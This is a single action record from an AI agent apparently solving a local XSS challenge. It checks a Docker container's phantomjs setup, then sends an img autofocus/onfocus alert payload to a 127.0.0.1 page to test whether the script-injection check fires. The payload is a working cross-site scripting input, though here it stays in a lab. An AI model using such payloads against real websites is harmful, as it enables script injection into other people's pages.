# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"check_phantomjs","params":{"command":"docker exec cf46be2ef110 sh -c 'which phantomjs; phantomjs --version 2\u003e\u00261 | head -3; echo ---; ls -la /python-docker/static | head -20; echo ---; cat /python-docker/requirements.txt; echo ---; cat /python-docker/README.md' 2\u003e\u00261 | head -60","timeout":40},"reason":"确认容器内 phantomjs 是否可用及 static 目录状态","tool_name":"bash"},{"identifier":"test_focus_payload","params":{"query":{"name":"\u003cimg src=x autofocus onfocus=alert(\"XSS\")\u003e"},"save-packet":true,"timeout":20,"url":"http://127.0.0.1:32960/page"},"reason":"用 autofocus/onfocus 载荷验证 check.js 的焦点派发路径是否触发 alert","tool_name":"do_http_request"}],"identifier":"diagnose_check_runner"}
```

